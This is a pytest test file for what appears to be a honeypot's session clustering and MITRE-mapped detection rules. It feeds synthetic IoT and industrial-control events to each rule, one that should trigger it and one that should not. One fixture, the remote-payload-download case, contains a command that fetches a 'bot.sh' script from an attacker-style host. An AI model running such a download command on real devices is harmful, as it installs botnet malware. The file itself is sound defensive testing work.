"""Tests for Stage 4 session clustering and YAML detection rules (every rule tested match + non-match)."""

from __future__ import annotations

import sys
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import pytest

API_DIR = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(API_DIR))

from detection import (  # noqa: E402
    SEVERITY_ORDER,
    cluster_sessions,
    evaluate_all_sessions,
    load_rules,
)
from detection.rules_engine import evaluate_rule  # noqa: E402

VERIFIED_MITRE_IDS = {
    "T1046",
    "T1595",
    "T1110",
    "T1078",
    "T1565",
    "T1105",
    "T1529",
    "T1059",
    "T1082",
    "T1083",
    "T0801",
    "T0855",
    "T0836",
}


def _ev(
    *,
    offset_s: int = 0,
    src_ip: str = "10.113.137.55",
    device_id: str = "ip-camera",
    sensor_id: str = "pi",
    protocol: str = "http",
    dst_port: int = 80,
    event_type: str = "http_request",
    outcome: str = "success",
    **extra: Any,
) -> dict[str, Any]:
    base = datetime(2026, 12, 6, 12, 0, 0, tzinfo=timezone.utc) + timedelta(seconds=offset_s)
    doc = {
        "schema_version": "1.0",
        "event_id": f"ev-{uuid.uuid4().hex[:12]}",
        "event_time": base.strftime("%Y-%m-%dT%H:%M:%S.%fZ"),
        "sensor_id": sensor_id,
        "device_id": device_id,
        "device_ip": "10.113.137.120",
        "src_ip": src_ip,
        "src_port": 51000 + offset_s,
        "dst_port": dst_port,
        "transport": "tcp",
        "protocol": protocol,
        "connection_id": f"conn-{offset_s}",
        "event_type": event_type,
        "outcome": outcome,
    }
    doc.update(extra)
    return doc


def _single_session(events: list[dict[str, Any]]) -> dict[str, Any]:
    now_ts = datetime(2026, 12, 6, 12, 0, 10, tzinfo=timezone.utc).timestamp()
    sessions = cluster_sessions(events, quiet_seconds=60, now_ts=now_ts)
    assert len(sessions) == 1
    return sessions[0]


def test_rule_catalog_count_and_mitre_ids() -> None:
    rules = load_rules()
    assert 15 <= len(rules) <= 25
    for rule in rules:
        assert rule.mitre_id in VERIFIED_MITRE_IDS, f"Unverified MITRE ID in {rule.id}: {rule.mitre_id}"
        assert rule.description
        assert rule.severity in SEVERITY_ORDER


RULE_CASES: dict[str, tuple[list[dict[str, Any]], list[dict[str, Any]]]] = {
    "R01_multi_port_recon": (
        [_ev(offset_s=0, dst_port=80), _ev(offset_s=1, dst_port=554), _ev(offset_s=2, dst_port=22)],
        [_ev(offset_s=0, dst_port=80), _ev(offset_s=1, dst_port=80), _ev(offset_s=2, dst_port=443)],
    ),
    "R02_multi_device_sweep": (
        [
            _ev(offset_s=0, device_id="ip-camera", sensor_id="pi"),
            _ev(offset_s=1, device_id="dvr-recorder", sensor_id="vm-a"),
            _ev(offset_s=2, device_id="edge-server", sensor_id="vm-c"),
        ],
        [
            _ev(offset_s=0, device_id="ip-camera", sensor_id="pi"),
            _ev(offset_s=1, device_id="dvr-recorder", sensor_id="vm-a"),
        ],
    ),
    "R03_sensitive_web_probing": (
        [
            _ev(offset_s=0, protocol="http", path="/admin", outcome="failure"),
            _ev(offset_s=1, protocol="http", path="/cgi-bin/login", outcome="failure"),
            _ev(offset_s=2, protocol="http", path="/api/system", outcome="failure"),
        ],
        [
            _ev(offset_s=0, protocol="http", path="/", outcome="success"),
            _ev(offset_s=1, protocol="http", path="/styles.css", outcome="success"),
            _ev(offset_s=2, protocol="http", path="/snapshot.jpg", outcome="success"),
        ],
    ),
    "R04_rtsp_stream_probing": (
        [_ev(offset_s=0, protocol="rtsp", dst_port=554, event_type="read", path="/stream1")],
        [_ev(offset_s=0, protocol="rtsp", dst_port=554, event_type="connect")],
    ),
    "R05_credential_brute_force": (
        [
            _ev(offset_s=i, protocol="ssh", dst_port=22, event_type="auth_attempt", outcome="failure", username="admin")
            for i in range(4)
        ],
        [
            _ev(offset_s=i, protocol="ssh", dst_port=22, event_type="auth_attempt", outcome="failure", username="admin")
            for i in range(2)
        ],
    ),
    "R06_default_credential_login": (
        [_ev(offset_s=0, event_type="auth_attempt", outcome="success", username="admin")],
        [_ev(offset_s=0, event_type="auth_attempt", outcome="success", username="svc_custom_99")],
    ),
    "R07_brute_force_compromise": (
        [
            _ev(offset_s=0, event_type="auth_attempt", outcome="failure", username="admin"),
            _ev(offset_s=1, event_type="auth_attempt", outcome="failure", username="admin"),
            _ev(offset_s=2, event_type="auth_attempt", outcome="success", username="admin"),
        ],
        [
            _ev(offset_s=0, event_type="auth_attempt", outcome="failure", username="admin"),
            _ev(offset_s=1, event_type="auth_attempt", outcome="failure", username="admin"),
        ],
    ),
    "R08_multi_device_credential_spray": (
        [
            _ev(offset_s=0, device_id="ip-camera", event_type="auth_attempt", outcome="failure", username="admin"),
            _ev(offset_s=1, device_id="dvr-recorder", event_type="auth_attempt", outcome="failure", username="admin"),
        ],
        [
            _ev(offset_s=0, device_id="ip-camera", event_type="auth_attempt", outcome="failure", username="admin"),
            _ev(offset_s=1, device_id="ip-camera", event_type="auth_attempt", outcome="failure", username="root"),
        ],
    ),
    "R09_camera_nvr_setting_tamper": (
        [_ev(offset_s=0, device_id="ip-camera", protocol="http", event_type="write", path="/settings")],
        [_ev(offset_s=0, device_id="ip-camera", protocol="http", event_type="http_request", path="/settings")],
    ),
    "R10_firmware_or_file_upload": (
        [_ev(offset_s=0, device_id="ip-camera", event_type="upload_attempt", path="/system/upload")],
        [_ev(offset_s=0, device_id="ip-camera", event_type="http_request", path="/system")],
    ),
    "R11_device_reboot_disruption": (
        [_ev(offset_s=0, device_id="dvr-recorder", protocol="http", event_type="command", command="reboot", path="/system/reboot")],
        [_ev(offset_s=0, device_id="dvr-recorder", protocol="http", event_type="http_request", path="/system")],
    ),
    "R12_shell_command_execution": (
        [_ev(offset_s=0, device_id="edge-server", protocol="ssh", dst_port=22, event_type="command", command="id")],
        [_ev(offset_s=0, device_id="edge-server", protocol="http", dst_port=80, event_type="command", command="id")],
    ),
    "R13_shell_host_discovery": (
        [
            _ev(
                offset_s=0,
                device_id="dvr-recorder",
                protocol="telnet",
                dst_port=23,
                event_type="command",
                command="uname -a",
            )
        ],
        [
            _ev(
                offset_s=0,
                device_id="dvr-recorder",
                protocol="telnet",
                dst_port=23,
                event_type="command",
                command="echo hello",
            )
        ],
    ),
    "R14_remote_payload_download": (
        [
            _ev(
                offset_s=0,
                device_id="dvr-recorder",
                protocol="telnet",
                dst_port=23,
                event_type="download_attempt",
                command="wget http://10.113.137.55:9999/bot.sh",
            )
        ],
        [_ev(offset_s=0, device_id="dvr-recorder", protocol="telnet", dst_port=23, event_type="command", command="help")],
    ),
    "R15_modbus_process_monitoring": (
        [
            _ev(
                offset_s=0,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="read",
                command="fc3 addr=0 count=8",
            ),
            _ev(
                offset_s=1,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="read",
                command="fc1 addr=0 count=8",
            ),
        ],
        [
            _ev(
                offset_s=0,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="read",
                command="fc43 device_id",
            )
        ],
    ),
    "R16_modbus_unauthorized_write": (
        [
            _ev(
                offset_s=0,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="write",
                command="fc5 addr=0 val=1",
            )
        ],
        [
            _ev(
                offset_s=0,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="read",
                command="fc3 addr=0 count=4",
            )
        ],
    ),
    "R17_modbus_setpoint_tampering": (
        [
            _ev(
                offset_s=0,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="write",
                command="fc6 addr=1 val=950",
            )
        ],
        [
            _ev(
                offset_s=0,
                device_id="industrial-plc",
                protocol="modbus",
                dst_port=502,
                event_type="write",
                command="fc5 addr=0 val=1",
            )
        ],
    ),
    "R18_ftp_file_enumeration": (
        [_ev(offset_s=0, device_id="industrial-plc", protocol="ftp", dst_port=21, event_type="command", command="LIST")],
        [_ev(offset_s=0, device_id="industrial-plc", protocol="ftp", dst_port=21, event_type="connect")],
    ),
    "R19_redis_datastore_discovery": (
        [_ev(offset_s=0, device_id="edge-server", protocol="redis", dst_port=6379, event_type="read", command="KEYS *")],
        [_ev(offset_s=0, device_id="edge-server", protocol="redis", dst_port=6379, event_type="command", command="PING")],
    ),
    "R20_redis_datastore_tampering": (
        [
            _ev(
                offset_s=0,
                device_id="edge-server",
                protocol="redis",
                dst_port=6379,
                event_type="write",
                command="SET edge:mode override",
            )
        ],
        [_ev(offset_s=0, device_id="edge-server", protocol="redis", dst_port=6379, event_type="read", command="INFO")],
    ),
    "R21_ics_ot_protocol_discovery": (
        [
            _ev(offset_s=0, device_id="building-controller", protocol="coap", dst_port=5683, event_type="read", command="GET /.well-known/core"),
            _ev(offset_s=1, device_id="building-controller", protocol="coap", dst_port=5683, event_type="read", command="GET /status"),
        ],
        [_ev(offset_s=0, device_id="building-controller", protocol="coap", dst_port=5683, event_type="read", command="GET /status")],
    ),
    "R22_ics_ot_control_write": (
        [
            _ev(offset_s=0, device_id="building-controller", protocol="coap", dst_port=5683, event_type="write", command="PUT /control"),
        ],
        [_ev(offset_s=0, device_id="building-controller", protocol="coap", dst_port=5683, event_type="read", command="GET /status")],
    ),
    "R23_ot_hmi_web_tamper": (
        [
            _ev(offset_s=0, device_id="s7-plc", protocol="http", dst_port=80, event_type="write", command="POST /control"),
        ],
        [_ev(offset_s=0, device_id="s7-plc", protocol="http", dst_port=80, event_type="read", command="GET /status")],
    ),
    "R24_vnc_remote_auth_probe": (
        [
            _ev(offset_s=0, device_id="hmi-panel", protocol="vnc", dst_port=5900, event_type="auth_attempt", command="VNC auth"),
        ],
        [_ev(offset_s=0, device_id="hmi-panel", protocol="vnc", dst_port=5900, event_type="connect", command="VNC connect")],
    ),
    "R25_network_service_tamper": (
        [
            _ev(offset_s=0, device_id="iot-gateway", protocol="mqtt", dst_port=1883, event_type="write", command="PUBLISH field/relay"),
        ],
        [_ev(offset_s=0, device_id="iot-gateway", protocol="mqtt", dst_port=1883, event_type="read", command="SUBSCRIBE field/#")],
    ),
}


def test_every_rule_has_explicit_match_and_non_match_cases() -> None:
    rules = {r.id: r for r in load_rules()}
    assert set(rules.keys()) == set(RULE_CASES.keys())


@pytest.mark.parametrize("rule_id", sorted(RULE_CASES.keys()))
def test_rule_match_and_non_match(rule_id: str) -> None:
    rules = {r.id: r for r in load_rules()}
    rule = rules[rule_id]
    pos_events, neg_events = RULE_CASES[rule_id]

    pos_sess = _single_session(pos_events)
    hit = evaluate_rule(pos_sess, rule)
    assert hit is not None, f"Rule {rule_id} failed to match its positive case"
    assert hit["rule_id"] == rule_id
    assert hit["mitre_id"] == rule.mitre_id
    assert len(hit["event_ids"]) >= 1
    assert set(hit["event_ids"]).issubset({e["event_id"] for e in pos_events})

    neg_sess = _single_session(neg_events)
    miss = evaluate_rule(neg_sess, rule)
    assert miss is None, f"Rule {rule_id} unexpectedly matched its negative case: {miss}"


def test_open_session_detects_immediately_and_splits_after_quiet_period() -> None:
    rules = load_rules()
    now_ts = datetime(2026, 12, 6, 12, 2, 5, tzinfo=timezone.utc).timestamp()

    # Two bursts from same IP separated by 90s (> 60s quiet period); second burst is open right now.
    events = [
        _ev(offset_s=0, device_id="ip-camera", event_type="http_request", path="/", outcome="success"),
        _ev(
            offset_s=120,
            device_id="ip-camera",
            protocol="http",
            event_type="write",
            path="/settings",
            outcome="success",
        ),
    ]
    sessions, detections = evaluate_all_sessions(events, rules, quiet_seconds=60, now_ts=now_ts)
    assert len(sessions) == 2
    open_sess = [s for s in sessions if s["status"] == "open"][0]
    closed_sess = [s for s in sessions if s["status"] == "closed"][0]
    assert closed_sess["detection_count"] == 0
    assert open_sess["detection_count"] >= 1
    assert any(d["rule_id"] == "R09_camera_nvr_setting_tamper" for d in detections)


def test_benign_traffic_raises_zero_medium_or_higher_detections() -> None:
    rules = load_rules()
    events = [
        _ev(offset_s=0, device_id="ip-camera", protocol="http", dst_port=80, path="/", outcome="success"),
        _ev(offset_s=2, device_id="ip-camera", protocol="http", dst_port=80, path="/styles.css", outcome="success"),
        _ev(offset_s=5, device_id="ip-camera", protocol="http", dst_port=80, path="/snapshot.jpg", outcome="success"),
    ]
    now_ts = datetime(2026, 12, 6, 12, 0, 10, tzinfo=timezone.utc).timestamp()
    sessions, detections = evaluate_all_sessions(events, rules, quiet_seconds=60, now_ts=now_ts)
    assert len(sessions) == 1
    medium_plus = [d for d in detections if SEVERITY_ORDER.get(d["severity"], 0) >= SEVERITY_ORDER["medium"]]
    assert medium_plus == []
    assert detections == []
